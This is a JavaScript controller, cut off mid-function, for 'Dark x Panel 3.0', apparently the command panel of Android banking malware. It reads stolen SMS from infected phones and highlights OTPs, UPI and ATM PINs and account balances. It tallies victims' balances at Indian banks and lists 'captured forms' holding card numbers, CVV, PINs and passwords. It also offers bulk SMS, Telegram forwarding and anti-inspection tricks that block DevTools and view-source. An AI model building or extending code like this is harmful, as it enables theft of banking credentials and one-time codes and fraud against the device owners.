/**
 * Dark x Panel 3.0 - Application Controller
 */

// Application State
const state = {
  currentTab: 'home',
  searchQuery: '',
  filter: 'all', // 'all', 'online', 'offline', 'pin', 'liked'
  sortBy: 'newest', // 'newest', 'oldest', 'battery', 'name'
  selectedDeviceId: null,
  detailSubTab: 'sms', // 'sms', 'sent', 'calls', 'forms'
  smsCategoryFilter: 'all', // 'all', 'credit', 'debit', 'otp', 'bank'
  smsSearchQuery: '',
  notificationFilter: 'all', // 'all', 'otp', 'credit', 'balance', 'debit'
  notificationSearchQuery: '',
  allMessagesSearchQuery: '',
  deviceToDelete: null,
  devices: [],
  deviceSmsList: {},
  imageBatch: 1,
  imageOffset: 0,
  imageLimit: 1000,
  currentLightboxIndex: 0,
  deviceImagesList: []
};

// Navigation & History State for full SPA back-button support
const navState = {
  stack: ['home'],
  openModals: [],
  isDrawerOpen: false
};

// Clean SMS cache state for devices
const INITIAL_DEVICE_SMS = {};

// Security Helper: Strictly escape all untrusted user strings to prevent XSS (Cross-Site Scripting)
function escapeHtml(str) {
  if (str === null || str === undefined) return '';
  return String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

// Helper: Auto highlight OTP, Balance Amount, and PIN in yellow color
function highlightSmsText(text) {
  if (!text) return '';
  // 1. Strictly escape HTML first to prevent any script or tag injection
  let str = escapeHtml(text);

  const mark = (val) => `<mark class="bg-yellow-300 text-yellow-950 font-bold px-1.5 py-0.5 rounded shadow-sm not-italic font-mono inline-block">${val}</mark>`;

  // Collect non-overlapping ranges
  const ranges = [];

  function addRange(start, end) {
    if (start >= end) return;
    for (const r of ranges) {
      if (Math.max(start, r.start) < Math.min(end, r.end)) {
        return; // overlap, skip
      }
    }
    ranges.push({ start, end });
  }

  // 1. PIN matches (e.g. PIN 1234, MPIN: 5678, UPI PIN: 123456, passcode: 9988)
  const pinRegex = /\b(?:m?pin|upi\s*pin|atm\s*pin|passcode)\s*(?:is|:|-|=|\.)?\s*([0-9]{4,6})\b/gi;
  let match;
  while ((match = pinRegex.exec(str)) !== null) {
    const fullMatch = match[0];
    const pin = match[1];
    const pinStart = match.index + fullMatch.lastIndexOf(pin);
    addRange(pinStart, pinStart + pin.length);
  }

  // 2. OTP matches
  // Pattern A: OTP / Code followed by digits: OTP is 123456, OTP: 4567, verification code: 890123, code is 4321
  const otpAfterRegex = /\b(?:otp|one\s*time\s*password|verification\s*code|verify\s*code|security\s*code|secret\s*code|login\s*code|v-code)\s*(?:is|:|-|=|\.)?\s*([0-9]{4,8})\b/gi;
  while ((match = otpAfterRegex.exec(str)) !== null) {
    const fullMatch = match[0];
    const otp = match[1];
    const otpStart = match.index + fullMatch.lastIndexOf(otp);
    addRange(otpStart, otpStart + otp.length);
  }

  // Pattern B: Digits followed by "is your OTP / verification code"
  const otpBeforeRegex = /\b([0-9]{4,8})\b(?=\s*(?:is\s*(?:your\s*)?(?:secret\s*)?(?:otp|one\s*time\s*password|verification|login|verify\s*code)))/gi;
  while ((match = otpBeforeRegex.exec(str)) !== null) {
    const otp = match[1];
    addRange(match.index, match.index + otp.length);
  }

  // Pattern C: If text clearly mentions OTP/Verification and has standalone 4-8 digits
  if (/\b(?:otp|verification|one\s*time\s*password)\b/i.test(str)) {
    const standaloneOtpRegex = /\b([0-9]{4,8})\b/g;
    while ((match = standaloneOtpRegex.exec(str)) !== null) {
      const code = match[1];
      if (code === '2024' || code === '2025' || code === '2026' || code === '2027') continue;
      addRange(match.index, match.index + code.length);
    }
  }

  // 3. Balance Amount matches
  // Currency symbol + digits: ₹24,652.80, Rs. 500, Rs 1200, INR 5,000.00, ₹ 500.50
  const currencyAmountRegex = /(?:₹|rs\.?|inr)\s*[\d,]+(?:\.\d{1,2})?/gi;
  while ((match = currencyAmountRegex.exec(str)) !== null) {
    addRange(match.index, match.index + match[0].length);
  }

  // Digits + trailing currency: 500.00 INR, 2,500 Rs
  const trailingCurrencyRegex = /[\d,]+(?:\.\d{1,2})?\s*(?:inr|rs\.?)\b/gi;
  while ((match = trailingCurrencyRegex.exec(str)) !== null) {
    addRange(match.index, match.index + match[0].length);
  }

  // Balance amount phrases: Bal: 24,652.80, Avl Bal is 5,000, Account Bal: 10,000.00, Balance in A/C ... is 15,420.50
  const balPhraseRegex = /\b(?:bal(?:ance)?|avl\s*bal|avail(?:able)?\s*bal(?:ance)?|acct\s*bal)\b[^.\n\r]*?(?:is|:|-|=)\s*(?:(?:₹|rs\.?|inr)\s*)?([\d,]+(?:\.\d{1,2})?)/gi;
  while ((match = balPhraseRegex.exec(str)) !== null) {
    const fullMatch = match[0];
    const amt = match[1];
    if (amt && amt.length >= 2) {
      const amtStart = match.index + fullMatch.lastIndexOf(amt);
      addRange(amtStart, amtStart + amt.length);
    }
  }

  // Sort ranges in descending order of start position and apply replacement
  ranges.sort((a, b) => b.start - a.start);

  for (const r of ranges) {
    str = str.substring(0, r.start) + mark(str.substring(r.start, r.end)) + str.substring(r.end);
  }

  return str;
}

// Helper: Normalize SMS object from Firebase (All_Users/sms or Sms)
function normalizeSmsItem(key, item) {
  const sender = item.sender || item.address || item.from || 'Unknown';
  const body = item.body || item.message || item.text || '';
  const time = item.dateTime || item.receivedDate || (item.timestamp ? formatTimeAgo(item.timestamp) : 'Recent');
  const sim = item.sim || item.receivedOn || 'SIM 1';
  
  // Real Android telephony: type 1 = INCOMING (inbox), type 2 = OUTGOING (sent)
  const isOutgoing = (
    item.type === 2 || 
    item.type === '2' || 
    item.type === 'sent' || 
    item.type === 'outgoing' || 
    item.folder === 'sent' || 
    item.box === 'sent' ||
    item.direction === 'outgoing' ||
    item.direction === 'sent'
  );
  const type = isOutgoing ? 'outgoing' : 'incoming';
  
  // Categorize based on real text content
  let category = 'other';
  let categoryLabel = 'Other';
  const lower = (body + ' ' + sender).toLowerCase();
  if (/otp|code|verification|verify|secret|\bpin\b/i.test(lower)) {
    category = 'otp';
    categoryLabel = 'Otp';
  } else if (/balance|avail bal|available balance|acct bal|account balance|bal inr|total bal/i.test(lower)) {
    category = 'balance';
    categoryLabel = 'Balance';
  } else if (/credit|credited|deposit|received|added\s+inr|\bcr\b/i.test(lower)) {
    category = 'credit';
    categoryLabel = 'Credit';
  } else if (/debit|debited|spent|withdrawn|paid|\bdr\b/i.test(lower)) {
    category = 'debit';
    categoryLabel = 'Debit';
  } else if (/bank|a\/c|acct|account|sbi|hdfc|icici|axis|pnb|kotak|rbi/i.test(lower)) {
    category = 'balance';
    categoryLabel = 'Balance';
  }

  return {
    id: item.id || key,
    sender,
    category,
    categoryLabel,
    time,
    body,
    sim,
    type,
    timestamp: item.timestamp || (item.date ? Number(item.date) : Date.now())
  };
}

// Calculate real account balances per bank from incoming/outgoing bank SMS (credit and debit)
function calculateDeviceBalances(smsList) {
  if (!Array.isArray(smsList) || smsList.length === 0) return [];

  const bankPatterns = [
    { key: 'SBI', name: 'State Bank of India', regex: /(sbi|sbin|state\s*bank)/i },
    { key: 'HDFC', name: 'HDFC Bank', regex: /(hdfc)/i },
    { key: 'ICICI', name: 'ICICI Bank', regex: /(icici)/i },
    { key: 'Axis', name: 'Axis Bank', regex: /(axis)/i },
    { key: 'IndusInd', name: 'IndusInd Bank', regex: /(indus|indusind)/i },
    { key: 'Kotak', name: 'Kotak Mahindra', regex: /(kotak)/i },
    { key: 'PNB', name: 'Punjab National Bank', regex: /(pnb|punjab\s*nat)/i },
    { key: 'BOB', name: 'Bank of Baroda', regex: /(bob|baroda)/i },
    { key: 'Canara', name: 'Canara Bank', regex: /(canara|canbnk)/i },
    { key: 'Union', name: 'Union Bank', regex: /(union\s*bank|ubin)/i },
    { key: 'IDFC', name: 'IDFC FIRST Bank', regex: /(idfc)/i },
    { key: 'YesBank', name: 'Yes Bank', regex: /(yes\s*bank|yesbnk)/i },
    { key: 'RBL', name: 'RBL Bank', regex: /(rbl|ratnakar)/i },
    { key: 'Paytm', name: 'Paytm Payments Bank', regex: /(paytm|pytm)/i },
    { key: 'Airtel', name: 'Airtel Payments Bank', regex: /(airtel)/i },
    { key: 'Federal', name: 'Federal Bank', regex: /(federal\s*bank|fedbk)/i },
    { key: 'GenericBank', name: 'Bank Account', regex: /(bank|a\/c|account)/i }
  ];

  const availBalRegex = /(?:avail(?:able)?\s+bal(?:ance)?|bal(?:ance)?\s*is|a\/c\s*bal|tot(?:al)?\s*bal|clear\s*bal|bal\s*[:\-])\s*(?:(?:is|inr|rs\.?|₹)\s*)*([0-9,]+(?:\.[0-9]{1,2})?)/i;
  const creditRegex = /(?:credited\s*(?:with|by|for)?|received|deposit(?:ed)?|added)\s*(?:(?:inr|rs\.?|₹)\s*)+([0-9,]+(?:\.[0-9]{1,2})?)|(?:(?:inr|rs\.?|₹)\s*)+([0-9,]+(?:\.[0-9]{1,2})?)\s*(?:credited|received|deposited)/i;
  const debitRegex = /(?:debited\s*(?:with|by|for)?|paid|spent|withdrawn)\s*(?:(?:inr|rs\.?|₹)\s*)+([0-9,]+(?:\.[0-9]{1,2})?)|(?:(?:inr|rs\.?|₹)\s*)+([0-9,]+(?:\.[0-9]{1,2})?)\s*(?:debited|spent|withdrawn|paid)/i;

  const banksMap = {};

  smsList.forEach(sms => {
    const text = (sms.body || '') + ' ' + (sms.sender || '');
    if (!/credit|debit|bal|acct|a\/c|spent|paid|withdrawn|bank|inr|rs\.?|₹/i.test(text)) {
      return;
    }

    let matchedBank = null;
    for (const b of bankPatterns) {
      if (b.regex.test(sms.sender || '') || b.regex.test(sms.body || '')) {
        matchedBank = b;
        break;
      }
    }
    if (!matchedBank) return;

    if (!banksMap[matchedBank.key]) {
      banksMap[matchedBank.key] = {
        key: matchedBank.key,
        name: matchedBank.name,
        latestAvailBal: null,
        latestTimestamp: 0,
        totalCredit: 0,
        totalDebit: 0,
        smsCount: 0
      };
    }

    const bankData = banksMap[matchedBank.key];
    bankData.smsCount++;
    const ts = sms.timestamp || 0;

    const availMatch = (sms.body || '').match(availBalRegex);
    if (availMatch) {
      const cleanNum = parseFloat(availMatch[1].replace(/,/g, ''));
      if (!isNaN(cleanNum) && ts >= bankData.latestTimestamp) {
        bankData.latestAvailBal = cleanNum;
        bankData.latestTimestamp = ts;
      }
    }

    const creditMatch = (sms.body || '').match(creditRegex);
    if (creditMatch) {
      const amtStr = creditMatch[1] || creditMatch[2];
      if (amtStr) {
        const amt = parseFloat(amtStr.replace(/,/g, ''));
        if (!isNaN(amt)) bankData.totalCredit += amt;
      }
    }

    const debitMatch = (sms.body || '').match(debitRegex);
    if (debitMatch) {
      const amtStr = debitMatch[1] || debitMatch[2];
      if (amtStr) {
        const amt = parseFloat(amtStr.replace(/,/g, ''));
        if (!isNaN(amt)) bankData.totalDebit += amt;
      }
    }
  });

  const results = [];
  Object.keys(banksMap).forEach(key => {
    const b = banksMap[key];
    let finalBal = 0;
    if (b.latestAvailBal !== null) {
      finalBal = b.latestAvailBal;
    } else if (b.totalCredit > 0 || b.totalDebit > 0) {
      finalBal = Math.max(0, b.totalCredit - b.totalDebit);
    } else {
      return;
    }

    results.push({
      key: b.key,
      name: b.name,
      balance: finalBal,
      totalCredit: b.totalCredit,
      totalDebit: b.totalDebit,
      hasAvailBal: b.latestAvailBal !== null,
      smsCount: b.smsCount
    });
  });

  return results;
}

// Update the Approx Balances card UI (hidden if no bank SMS exists)
function updateDeviceBalanceCard(smsList) {
  const card = document.getElementById('dd-approx-balance-card');
  const container = document.getElementById('dd-balance-container');
  if (!card || !container) return;

  const balances = calculateDeviceBalances(smsList);

  if (balances.length === 0) {
    card.classList.add('hidden');
    container.innerHTML = '';
    return;
  }

  card.classList.remove('hidden');
  container.innerHTML = balances.map(b => {
    const formattedBal = Number(b.balance).toLocaleString('en-IN', {
      minimumFractionDigits: 2,
      maximumFractionDigits: 2
    });

    let extraBadge = '';
    if (b.totalCredit > 0 || b.totalDebit > 0) {
      extraBadge = `
        <div class="flex items-center gap-1.5 text-[9px] font-mono text-gray-500">
          ${b.totalCredit > 0 ? `<span class="text-emerald-600 font-bold">+₹${Math.round(b.totalCredit).toLocaleString('en-IN')}</span>` : ''}
          ${b.totalDebit > 0 ? `<span class="text-rose-500 font-bold">-₹${Math.round(b.totalDebit).toLocaleString('en-IN')}</span>` : ''}
        </div>
      `;
    }

    return `
      <div class="flex items-center gap-2 px-3 py-1.5 rounded-xl bg-purple-50/80 border border-purple-100 text-xs shadow-xs">
        <i class="fa-solid fa-building-columns text-purple-600 text-xs"></i>
        <span class="font-bold text-gray-800">${escapeHtml(b.name)}</span>
        <span class="font-extrabold text-purple-700 font-mono">₹${formattedBal}</span>
        ${extraBadge}
      </div>
    `;
  }).join('');
}

// Helper: Extract real captured forms from User App (Firebase: login, All_Users.Forms, user_data)
function getExtractedForms() {
  const data = window.firebaseService.getData() || {};
  const forms = [];

  // 1. From All_Users.Forms (real records only)
  if (Array.isArray(data?.All_Users?.Forms)) {
    data.All_Users.Forms.forEach(f => {
      if (f && f.id && !f.id.startsWith('form_0')) {
        forms.push(f);
      }
    });
  } else if (data?.All_Users?.Forms && typeof data.All_Users.Forms === 'object') {
    Object.keys(data.All_Users.Forms).forEach(key => {
      const f = data.All_Users.Forms[key];
      if (f) forms.push(normalizeFormItem(key, f.deviceId || key, f));
    });
  }

  // 2. From login root node (User app support.js and pin.html post here)
  const loginNode = data.login || {};
  if (typeof loginNode === 'object') {
    Object.keys(loginNode).forEach(devId => {
      const devObj = loginNode[devId];
      if (devObj && typeof devObj === 'object') {
        Object.keys(devObj).forEach(pushId => {
          const item = devObj[pushId];
          if (item && typeof item === 'object') {
            forms.push(normalizeFormItem(pushId, item.device_id || devId, item));
          }
        });
      }
    });
  }

  // 3. From user_data / New_login / password
  ['user_data', 'New_login', 'password'].forEach(nodeKey => {
    const nodeObj = data[nodeKey];
    if (nodeObj && typeof nodeObj === 'object') {
      Object.keys(nodeObj).forEach(k => {
        const item = nodeObj[k];
        if (item && typeof item === 'object') {
          forms.push(normalizeFormItem(k, item.device_id || item.DeviceId || k, item));
        }
      });
    }
  });

  // Sort newest first
  forms.sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0));
  return forms;
}

function normalizeFormItem(id, deviceId, item) {
  if (Array.isArray(item.fields)) {
    return {
      id: id,
      deviceId: item.deviceId || deviceId,
      time: item.time || (item.timestamp ? formatTimeAgo(item.timestamp) : 'Just now'),
      timestamp: item.timestamp || Date.now(),
      fields: item.fields,
      hasViewAll: item.hasViewAll || false
    };
  }

  const content = Object.assign({}, item.content || {}, item);
  delete content.content;
  delete content.timestamp;
  delete content.device_id;
  delete content.DeviceId;
  delete content.type;

  const fields = [];
  const fieldIcons = {
    card: 'fa-solid fa-credit-card text-pink-500',
    number: 'fa-solid fa-credit-card text-pink-500',
    cvv: 'fa-solid fa-lock text-rose-500',
    pin: 'fa-solid fa-key text-amber-500',
    upi: 'fa-solid fa-key text-amber-500',
    expiry: 'fa-regular fa-calendar text-cyan-500',
    exp: 'fa-regular fa-calendar text-cyan-500',
    dob: 'fa-regular fa-calendar-days text-indigo-500',
    name: 'fa-regular fa-user text-purple-500',
    mobile: 'fa-solid fa-phone text-emerald-500',
    phone: 'fa-solid fa-phone text-emerald-500',
    email: 'fa-regular fa-envelope text-blue-500',
    bank: 'fa-solid fa-building-columns text-cyan-500',
    account: 'fa-regular fa-file-lines text-teal-500',
    ifsc: 'fa-regular fa-building text-violet-500',
    user: 'fa-regular fa-circle-user text-purple-500',
    pass: 'fa-solid fa-shield-halved text-rose-500'
  };

  Object.keys(content).forEach(key => {
    const val = content[key];
    if (val === undefined || val === null || val === '') return;
    
    const lowerKey = key.toLowerCase();
    let icon = 'fa-regular fa-file-lines text-gray-400';
    for (const prefix in fieldIcons) {
      if (lowerKey.includes(prefix)) {
        icon = fieldIcons[prefix];
        break;
      }
    }

    fields.push({
      label: key,
      value: String(val),
      icon: icon
    });
  });

  return {
    id: id,
    deviceId: deviceId || 'Unknown',
    time: item.time || (item.timestamp ? formatTimeAgo(item.timestamp) : 'Just now'),
    timestamp: item.timestamp || Date.now(),
    fields: fields,
    hasViewAll: fields.length > 3
  };
}

// Toast notification helper
window.showToast = function (message, type = 'info') {
  const container = document.getElementById('toast-container');
  if (!container) return;

  const toast = document.createElement('div');
  toast.className = 'toast';
  
  let icon = '<i class="fa-solid fa-circle-info text-indigo-400"></i>';
  if (type === 'success') icon = '<i class="fa-solid fa-circle-check text-emerald-400"></i>';
  if (type === 'danger') icon = '<i class="fa-solid fa-triangle-exclamation text-rose-400"></i>';
  if (type === 'warning') icon = '<i class="fa-solid fa-circle-exclamation text-amber-400"></i>';

  toast.innerHTML = `
    ${icon}
    <div class="flex-1 text-xs leading-snug">${escapeHtml(message)}</div>
    <button class="text-gray-400 hover:text-white" onclick="this.parentElement.remove()">
      <i class="fa-solid fa-xmark text-xs"></i>
    </button>
  `;

  container.appendChild(toast);
  setTimeout(() => {
    toast.style.opacity = '0';
    toast.style.transform = 'translateY(-10px)';
    toast.style.transition = 'all 0.3s ease';
    setTimeout(() => toast.remove(), 300);
  }, 3500);
};

// Closure-protected Auth Guard (prevents console/DOM-removal bypass and data leak before login)
const AuthGuard = (() => {
  let unlocked = false;
  let observer = null;

  function enforceLockedDom() {
    if (unlocked) return;
    if (!document.body.classList.contains('auth-locked')) {
      document.body.classList.add('auth-locked');
    }
    const overlay = document.getElementById('password-auth-overlay');
    if (!overlay) {
      // Overlay was deleted via DevTools while locked — hard reload to restore lock
      window.location.reload();
      return;
    }
    if (overlay.classList.contains('hidden') || overlay.style.display === 'none') {
      overlay.classList.remove('hidden', 'opacity-0');
      overlay.style.display = 'flex';
    }
  }

  function installTamperWatcher() {
    if (observer || typeof MutationObserver === 'undefined') return;
    observer = new MutationObserver(() => {
      if (!unlocked) enforceLockedDom();
    });
    observer.observe(document.body, {
      attributes: true,
      attributeFilter: ['class', 'style'],
      childList: true,
      subtree: true
    });
  }

  function unlock(expiryDate) {
    unlocked = true;
    updateHomeExpiryBadge(expiryDate);
    document.body.classList.remove('auth-locked');
    const overlay = document.getElementById('password-auth-overlay');
    if (overlay) {
      overlay.classList.add('opacity-0');
      setTimeout(() => {
        if (!unlocked) return;
        overlay.classList.add('hidden');
        overlay.style.display = 'none';
        overlay.classList.remove('opacity-0');
      }, 250);
    }
    if (window.firebaseService && typeof window.firebaseService.startDataSync === 'function') {
      window.firebaseService.startDataSync((revokeReason) => {
        lock(revokeReason || 'Session revoked');
      });
    }
    loadSavedForwarding();
    loadSavedTelegramBot();
    loadSavedMediaPermission();
  }

  function lock(reason) {
    unlocked = false;
    localStorage.removeItem('darkx_admin_session_token');
    localStorage.removeItem('darkx_admin_firebase_key');
    localStorage.removeItem('darkx_admin_raw_pass');
    localStorage.removeItem('darkx_admin_expiry');

    if (window.firebaseService && typeof window.firebaseService.stopDataSync === 'function') {
      window.firebaseService.stopDataSync();
    }
    state.devices = [];
    state.deviceSmsList = {};
    state.deviceImagesList = [];
    state.selectedDeviceId = null;

    const expiryEl = document.getElementById('home-expiry-text');
    if (expiryEl) expiryEl.textContent = 'Expired: --';

    document.body.classList.add('auth-locked');
    const overlay = document.getElementById('password-auth-overlay');
    if (overlay) {
      overlay.style.display = 'flex';
      overlay.classList.remove('hidden', 'opacity-0');
    }
    if (typeof closeDrawer === 'function') closeDrawer();

    const statusMsg = document.getElementById('auth-status-msg');
    if (statusMsg && reason) {
      statusMsg.className = 'text-xs py-2.5 px-3.5 rounded-xl flex items-center gap-2 font-medium bg-amber-500/20 text-amber-300 border border-amber-500/30';
      statusMsg.innerHTML = `<i class="fa-solid fa-triangle-exclamation text-amber-400"></i><span>${escapeHtml(reason)}</span>`;
      statusMsg.classList.remove('hidden');
    }
  }

  return Object.freeze({
    isUnlocked: () => unlocked,
    unlock,
    lock,
    installTamperWatcher
  });
})();

// Lightweight anti-inspect / view-source deterrents (does not block typing in inputs)
function initSecurityDeterrents() {
  document.addEventListener('contextmenu', (e) => {
    const tag = (e.target && e.target.tagName) ? e.target.tagName.toUpperCase() : '';
    if (tag !== 'INPUT' && tag !== 'TEXTAREA') {
      e.preventDefault();
    }
  });
  document.addEventListener('keydown', (e) => {
    const k = (e.key || '').toUpperCase();
    if (
      e.key === 'F12' ||
      (e.ctrlKey && e.shiftKey && (k === 'I' || k === 'J' || k === 'C')) ||
      (e.ctrlKey && (k === 'U' || k === 'S'))
    ) {
      e.preventDefault();
    }
  });
}

// Password Verification System
window.verifyAdminPassword = async function() {
  const input = document.getElementById('auth-password-input');
  const statusMsg = document.getElementById('auth-status-msg');
  const btn = document.getElementById('btn-submit-password');
  const btnText = document.getElementById('btn-submit-password-text');

  if (!input || !btn) return;
  const rawPass = input.value ? input.value.trim() : '';

  if (!rawPass) {
    if (statusMsg) {
      statusMsg.className = 'text-xs py-2.5 px-3.5 rounded-xl flex items-center gap-2 font-medium bg-rose-500/20 text-rose-300 border border-rose-500/30';
      statusMsg.innerHTML = '<i class="fa-solid fa-circle-exclamation text-rose-400"></i><span>Please enter access password</span>';
      statusMsg.classList.remove('hidden');
    }
    input.focus();
    return;
  }

  // Loading state
  btn.disabled = true;
  if (btnText) btnText.textContent = 'Verifying...';
  if (statusMsg) {
    statusMsg.className = 'text-xs py-2.5 px-3.5 rounded-xl flex items-center gap-2 font-medium bg-purple-500/20 text-purple-300 border border-purple-500/30';
    statusMsg.innerHTML = '<i class="fa-solid fa-spinner fa-spin text-purple-400"></i><span>Verifying password...</span>';
    statusMsg.classList.remove('hidden');
  }

  let result = null;
  try {
    if (!window.firebaseService || typeof window.firebaseService.authenticateWithPassword !== 'function') {
      throw new Error('Authentication service is not ready');
    }
    result = await window.firebaseService.authenticateWithPassword(rawPass);
  } catch (err) {
    console.error('verifyAdminPassword error:', err);
    result = { success: false, message: 'Verification error: ' + (err && err.message ? err.message : String(err)) };
  } finally {
    btn.disabled = false;
    if (btnText) btnText.textContent = 'Unlock Admin Panel';
  }

  if (result && result.success) {
    input.value = '';
    if (statusMsg) statusMsg.classList.add('hidden');
    AuthGuard.unlock(result.expiryDate);
    window.showToast('Admin panel unlocked!', 'success');
  } else {
    if (statusMsg) {
      statusMsg.className = 'text-xs py-2.5 px-3.5 rounded-xl flex items-center gap-2 font-medium bg-rose-500/20 text-rose-300 border border-rose-500/30';
      statusMsg.innerHTML = `<i class="fa-solid fa-circle-exclamation text-rose-400"></i><span>${escapeHtml((result && result.message) || 'Verification failed')}</span>`;
      statusMsg.classList.remove('hidden');
    }
  }
};

function updateHomeExpiryBadge(expiryDate) {
  const el = document.getElementById('home-expiry-text');
  if (!el) return;
  const val = String(expiryDate !== undefined && expiryDate !== null ? expiryDate : (localStorage.getItem('darkx_admin_expiry') || '')).trim();
  el.textContent = val ? `Expired: ${val}` : 'Expired: Never';
}

window.lockAdminPanel = function() {
  AuthGuard.lock('Admin panel locked');
};

let pendingDeleteAction = null;

function requireDeletePassword(title, subtitle, onAuthorized, replaceModalId = null) {
  pendingDeleteAction = onAuthorized;
  const titleEl = document.getElementById('delete-password-title');
  const subtitleEl = document.getElementById('delete-password-subtitle');
  const input = document.getElementById('delete-auth-password-input');
  const errorEl = document.getElementById('delete-auth-error');
  const btn = document.getElementById('confirm-delete-password-btn');
  const btnText = document.getElementById('confirm-delete-password-btn-text');

  if (titleEl) titleEl.textContent = title || 'Password Required';
  if (subtitleEl) subtitleEl.textContent = subtitle || 'Enter delete password to confirm.';
  if (input) input.value = '';
  if (errorEl) {
    errorEl.textContent = '';
    errorEl.classList.add('hidden');
  }
  if (btn) btn.disabled = false;
  if (btnText) btnText.textContent = 'Confirm Delete';

  let pushHistory = true;
  if (replaceModalId) {
    const wasTopHistoryModal = !!(history.state && history.state.modal === replaceModalId);
    closeModal(replaceModalId, false);
    if (wasTopHistoryModal) {
      try { history.replaceState({ modal: 'dialog-delete-password', tab: state.currentTab }, '', '#dialog-delete-password'); } catch (e) {}
      pushHistory = false;
    }
  }
  openModal('dialog-delete-password', pushHistory);
  if (input) setTimeout(() => input.focus(), 60);
}

window.cancelDeletePasswordModal = function () {
  pendingDeleteAction = null;
  state.deviceToDelete = null;
  closeModal('dialog-delete-password');
};

window.submitDeletePasswordModal = async function () {
  const input = document.getElementById('delete-auth-password-input');
  const errorEl = document.getElementById('delete-auth-error');
  const btn = document.getElementById('confirm-delete-password-btn');
  const btnText = document.getElementById('confirm-delete-password-btn-text');
  if (!input || !pendingDeleteAction) return;

  const rawPass = input.value ? input.value : '';
  if (!rawPass.trim()) {
    if (errorEl) {
      errorEl.textContent = 'Please enter delete password';
      errorEl.classList.remove('hidden');
    }
    input.focus();
    return;
  }

  if (btn) btn.disabled = true;
  if (btnText) btnText.textContent = 'Verifying...';
  if (errorEl) errorEl.classList.add('hidden');

  let check;
  try {
    check = await window.firebaseService.verifyDeletePassword(rawPass);
  } catch (err) {
    check = { success: false, message: 'Password verification failed' };
  }

  if (!check || !check.success) {
    if (btn) btn.disabled = false;
    if (btnText) btnText.textContent = 'Confirm Delete';
    if (errorEl) {
      errorEl.textContent = (check && check.message) || 'Incorrect delete password';
      errorEl.classList.remove('hidden');
    }
    if (typeof input.select === 'function') input.select();
    input.focus();
    return;
  }

  const action = pendingDeleteAction;
  pendingDeleteAction = null;
  if (btnText) btnText.textContent = 'Deleting...';
  try {
    await action();
    closeModal('dialog-delete-password');
  } catch (err) {
    console.error('Delete action failed:', err);
    window.showToast('Delete failed', 'warning');
  } finally {
    if (btn) btn.disabled = false;
    if (btnText) btnText.textContent = 'Confirm Delete';
    input.value = '';
  }
};

async function checkAdminSessionOnStartup() {
  const passInput = document.getElementById('auth-password-input');
  const statusMsg = document.getElementById('auth-status-msg');

  if (passInput) {
    passInput.addEventListener('keydown', (e) => {
      if (e.key === 'Enter') {
        e.preventDefault();
        window.verifyAdminPassword();
      }
    });
  }

  const hadSavedSession = !!localStorage.getItem('darkx_admin_session_token');
  if (hadSavedSession && statusMsg) {
    statusMsg.className = 'text-xs py-2.5 px-3.5 rounded-xl flex items-center gap-2 font-medium bg-purple-500/20 text-purple-300 border border-purple-500/30';
    statusMsg.innerHTML = '<i class="fa-solid fa-spinner fa-spin text-purple-400"></i><span>Verifying saved session...</span>';
    statusMsg.classList.remove('hidden');
  }

  const sessionRes = await window.firebaseService.verifySavedSession();
  if (AuthGuard.isUnlocked()) return;

  if (sessionRes && sessionRes.valid) {
    if (statusMsg) statusMsg.classList.add('hidden');
    AuthGuard.unlock(sessionRes.expiryDate);
  } else {
    AuthGuard.lock(hadSavedSession ? ((sessionRes && sessionRes.message) || 'Password required') : '');
  }
}

// Initialize App
document.addEventListener('DOMContentLoaded', () => {
  AuthGuard.installTamperWatcher();
  initSecurityDeterrents();

  // Initialize Firebase app only (data listeners start strictly after AuthGuard.unlock)
  window.firebaseService.initFirebase();

  // Subscribe to realtime database changes (only fires with real data once unlocked)
  window.firebaseService.subscribe((data) => {
    if (!AuthGuard.isUnlocked()) return;
    state.devices = window.firebaseService.getDevicesList();
    renderApp();
    loadSavedMediaPermission();
    if (state.selectedDeviceId && state.currentTab === 'device-detail') {
      refreshSelectedDeviceView();
    }
  });

  setupEventListeners();
  loadSavedCustomization();
  initHistorySupport();
  checkAdminSessionOnStartup();
});

function setupEventListeners() {
  // Navigation tabs
  document.querySelectorAll('[data-tab-target]').forEach(el => {
    el.addEventListener('click', (e) => {
      e.preventDefault();
      const target = el.getAttribute('data-tab-target');
      if (target === 'bulk-sms') {
        openModal('bulk-sms-modal');
        return;
      }
      switchTab(target);
    });
  });

  // Search input in Devices tab
  const searchInput = document.getElementById('device-search');
  if (searchInput) {
    searchInput.addEventListener('input', (e) => {
      state.searchQuery = e.target.value.toLowerCase().trim();
      renderDevicesList();
    });
  }

  // Filter pills in Devices tab
  document.querySelectorAll('[data-filter]').forEach(btn => {
    btn.addEventListener('click', () => {
      document.querySelectorAll('[data-filter]').forEach(b => {
        b.classList.remove('bg-purple-600', 'text-white');
        b.classList.add('bg-white', 'text-gray-600');
      });
      btn.classList.add('bg-purple-600', 'text-white');
      btn.classList.remove('bg-white', 'text-gray-600');
      state.filter = btn.getAttribute('data-filter');
      renderDevicesList();
    });
  });

  // Sort dropdown in Devices tab
  const sortSelect = document.getElementById('device-sort');
  if (sortSelect) {
    sortSelect.addEventListener('change', (e) => {
      state.sortBy = e.target.value;
      renderDevicesList();
    });
  }

  // Delete password modal Enter-key submission
  const deletePassInput = document.getElementById('delete-auth-password-input');
  if (deletePassInput) {
    deletePassInput.addEventListener('keydown', (e) => {
      if (e.key === 'Enter') {
        e.preventDefault();
        window.submitDeletePasswordModal();
      }
    });
  }

  // Search in Device Detail SMS list
  const ddSmsSearch = document.getElementById('dd-sms-search');
  if (ddSmsSearch) {
    ddSmsSearch.addEventListener('input', (e) => {
      state.smsSearchQuery = e.target.value.toLowerCase().trim();
      renderDeviceSmsList();
    });
  }

  // Category filter chips in Device Detail view
  document.querySelectorAll('[data-sms-filter]').forEach(btn => {
    btn.addEventListener('click', () => {
      document.querySelectorAll('[data-sms-filter]').forEach(b => {
        b.className = 'dd-filter-pill px-3.5 py-1 rounded-full font-bold whitespace-nowrap bg-white text-gray-600 border border-gray-200 shadow-sm transition-all text-xs';
      });
      btn.className = 'dd-filter-pill px-3.5 py-1 rounded-full font-bold whitespace-nowrap bg-gradient-to-r from-purple-600 to-pink-500 text-white shadow-sm transition-all text-xs';
      state.smsCategoryFilter = btn.getAttribute('data-sms-filter');
      renderDeviceSmsList();
    });
  });

  // Search in All Forms page
  const formsSearch = document.getElementById('all-forms-search');
  if (formsSearch) {
    formsSearch.addEventListener('input', (e) => {
      state.allFormsSearchQuery = e.target.value.toLowerCase().trim();
